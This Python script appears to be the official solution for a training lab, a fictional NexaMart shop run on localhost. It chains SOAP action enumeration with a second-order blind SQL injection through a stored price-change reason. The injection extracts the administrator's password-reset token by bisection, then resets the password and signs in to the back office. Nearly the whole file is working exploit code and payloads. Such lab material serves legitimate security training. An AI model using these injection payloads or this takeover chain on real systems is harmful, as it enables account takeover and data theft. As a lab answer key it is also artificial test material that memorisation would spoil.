#!/usr/bin/env python3
"""SOAP-INS-03: Price-change previews. Complete solution script.

Recovers the administrator's reset token through PricingService. A fault for an unknown SOAPAction lists every
action the endpoint accepts, including the undocumented PreviewPriceChange; SubmitPriceChange stores a reason
safely, and the preview checks it against the pre-approved reasons by concatenation: withinPolicy true or
false.

Usage: python3 solve.py --shop http://127.0.0.1:8380 --cookie '<nexamart_session of the launched tab>'

Standard library only, no internet needed; runs in under a minute.
"""
import argparse
import http.cookies
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LEARNER = ("casey.morgan", "NexaShop!24")
NEW_PASSWORD = "Takeover-Pass-2024!"
TOKEN_ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyz"  # reset tokens: 20 lowercase letters and digits


class Failed(Exception):
    """A step did not answer as the vulnerable build does (for example on the patched build)."""


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Shop:
    """A small HTTP client for the shop: keeps its cookies and does not follow redirects."""

    def __init__(self, base: str, cookie: str):
        self.base = base.rstrip("/")
        self.cookies = {"nexamart_session": cookie}
        self.opener = urllib.request.build_opener(_NoRedirect)

    def request(self, method, path, body=None, headers=None):
        headers = dict(headers or {})
        headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.cookies.items())
        if isinstance(body, str):
            body = body.encode("utf-8")
        req = urllib.request.Request(self.base + path, data=body, headers=headers, method=method)
        try:
            with self.opener.open(req, timeout=60) as r:
                status, hdrs, data = r.status, r.headers, r.read()
        except urllib.error.HTTPError as e:
            status, hdrs, data = e.code, e.headers, e.read()
        for raw in hdrs.get_all("Set-Cookie") or []:
            jar = http.cookies.SimpleCookie()
            jar.load(raw)
            self.cookies.update({name: morsel.value for name, morsel in jar.items()})
        return status, {k.lower(): v for k, v in hdrs.items()}, data.decode("utf-8", "replace")


def call(shop, method, path, key=None, body=None, headers=None):
    """One API request; JSON bodies are encoded here. Returns (status, headers, parsed JSON or None, text)."""
    headers = dict(headers or {})
    if key:
        headers["Authorization"] = f"Bearer {key}"
    if body is not None and not isinstance(body, (str, bytes)):
        body = json.dumps(body)
        headers.setdefault("Content-Type", "application/json")
    status, hdrs, text = shop.request(method, path, body, headers)
    try:
        data = json.loads(text)
    except ValueError:
        data = None
    return status, hdrs, data, text


def post_form(shop, path, fields, page=None):
    status, _, html = shop.request("GET", page or path)
    m = re.search(r'name="csrf_token" value="([^"]+)"', html)
    if not m:
        raise Failed(f"no form on {page or path} (HTTP {status})")
    body = urllib.parse.urlencode(dict(fields, csrf_token=m.group(1)))
    return shop.request("POST", path, body, {"Content-Type": "application/x-www-form-urlencoded"})


def sign_in(shop, username, password):
    status, headers, _ = post_form(shop, "/account/login", {"username": username, "password": password})
    if status != 302:
        raise Failed(f"could not sign in as {username}")
    return headers.get("location", "")


def api_key(shop):
    """The signed-in account's API key, from the account page."""
    _, _, html = shop.request("GET", "/account")
    m = re.search(r'value="(nxk_[0-9]+_[0-9a-f]{24})"', html)
    if not m:
        raise Failed("no API key on the account page")
    return m.group(1)


def bisect(oracle, alphabet=TOKEN_ALPHABET, length=20):
    """Read a secret one character at a time; oracle(position, code) answers: is that character's code > code?"""
    out = ""
    for pos in range(1, length + 1):
        lo, hi = 0, len(alphabet) - 1
        while lo < hi:
            mid = (lo + hi) // 2
            if oracle(pos, ord(alphabet[mid])):
                lo = mid + 1
            else:
                hi = mid
        out += alphabet[lo]
        print(f"  {pos:2d}/{length} {out}", file=sys.stderr)
    return out


def take_over(shop, token):
    """Use the reset token, choose a new password and sign in as administrator."""
    page = f"/account/reset-password?token={token}"
    if 'name="confirm"' not in shop.request("GET", page)[2]:
        raise Failed(f"the reset page rejected the token {token!r}")
    status, _, _ = post_form(shop, "/account/reset-password",
                             {"token": token, "password": NEW_PASSWORD, "confirm": NEW_PASSWORD}, page=page)
    if status != 302:
        raise Failed("the new password was not accepted")
    if "/admin" not in sign_in(shop, "administrator", NEW_PASSWORD):
        raise Failed("signed in, but not to the back office")


def main(solve):
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--shop", default="http://127.0.0.1:8380", help="the shop's URL (default: %(default)s)")
    parser.add_argument("--cookie", required=True, help="the nexamart_session cookie of the tab the lab opened")
    parser.add_argument("--collab", default="", help="your collaborator domain, from the lab page (out-of-band labs)")
    args = parser.parse_args()
    started = time.monotonic()
    try:
        result = solve(Shop(args.shop, args.cookie), args)
    except Failed as exc:
        sys.exit(f"Failed: {exc}")
    print(f"Done in {time.monotonic() - started:.0f} s: {result}")


import base64
import html as _html
import os
import uuid
import xml.etree.ElementTree as ET
from xml.sax.saxutils import escape

SOAPENV = "http://schemas.xmlsoap.org/soap/envelope/"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"


def sandbox_account(shop):
    """The sandbox supplier account, from the shop's Suppliers page."""
    page = shop.request("GET", "/suppliers")[2]
    m = re.search(r'<td>Username</td><td class="mono">([^<]+)</td>.*?<td>Password</td><td class="mono">([^<]+)</td>',
                  page, re.S)
    if not m:
        raise Failed("no sandbox account on the Suppliers page")
    return _html.unescape(m.group(1)), _html.unescape(m.group(2))


def security(account):
    """A WS-Security UsernameToken with a fresh nonce (each nonce may be used once)."""
    nonce = base64.b64encode(os.urandom(16)).decode()
    return (f'<wsse:Security xmlns:wsse="{WSSE}"><wsse:UsernameToken><wsse:Username>{escape(account[0])}'
            f'</wsse:Username><wsse:Password>{escape(account[1])}</wsse:Password><wsse:Nonce>{nonce}</wsse:Nonce>'
            '</wsse:UsernameToken></wsse:Security>')


def soap(shop, path, action, body, header="", encoding="utf-8"):
    """POST one SOAP 1.1 envelope. Returns (HTTP status, response text)."""
    envelope = (f'<?xml version="1.0" encoding="{encoding.upper()}"?>\n<soap:Envelope xmlns:soap="{SOAPENV}">'
                f"<soap:Header>{header}</soap:Header><soap:Body>{body}</soap:Body></soap:Envelope>")
    status, _, text = shop.request("POST", path, envelope.encode(encoding),
                                   {"Content-Type": f"text/xml; charset={encoding}", "SOAPAction": f'"{action}"'})
    return status, text


def values(text, name):
    """The text of every element with this local name in a SOAP message."""
    try:
        root = ET.fromstring(text.encode("utf-8"))
    except ET.ParseError:
        return []
    return [el.text or "" for el in root.iter() if el.tag.rsplit("}", 1)[-1] == name]


def fault(text):
    """(faultstring, detail) of a SOAP fault, or None."""
    found = values(text, "faultstring")
    return (found[0], " ".join(values(text, "message"))) if found else None


PC = "urn:nexamart:supplier:pricing:2025"
PATH = "/soap/PricingService"


def solve(shop, args):
    account = sandbox_account(shop)  # page: the Suppliers page

    def call_op(action, inner, element=None):
        element = element or action
        body = f'<pc:{element} xmlns:pc="{PC}">{inner}</pc:{element}>'
        return soap(shop, PATH, f"{PC}#{action}", body, security(account))[1]

    # 1. An unknown action: the fault lists what the endpoint accepts.
    found = fault(call_op("Help", "", element="GetPriceChange"))
    if not found or "PreviewPriceChange" not in found[0]:
        raise Failed(f"no list of actions: {found}")

    def preview(reason):
        text = call_op("SubmitPriceChange", "<pc:sku>AUD-10013</pc:sku><pc:newPrice>0.01</pc:newPrice>"
                                            f"<pc:reason>{escape(reason)}</pc:reason>")
        change = values(text, "changeId")
        if not change:
            raise Failed(f"no change id: {fault(text)}")
        text = call_op("PreviewPriceChange", f"<pc:changeId>{change[0]}</pc:changeId>")
        answer = values(text, "withinPolicy")
        if not answer:
            raise Failed(f"no preview: {fault(text)}")
        return answer[0] == "true"

    # 2. A 99% price cut is outside the policy unless the reason is pre-approved; the reason is concatenated.
    if preview("Competitor price match") or not preview("x' OR 1=1-- -") or preview("x' OR 1=2-- -"):
        raise Failed("the stored reason does not decide the preview")
    token = bisect(lambda pos, code: preview(
        f"x' OR ORD(MID((SELECT token FROM password_resets WHERE user_id=1),{pos},1))>{code}-- -"))
    take_over(shop, token)  # page: the password reset form
    return f"reset token {token}; signed in as administrator"


if __name__ == "__main__":
    main(solve)
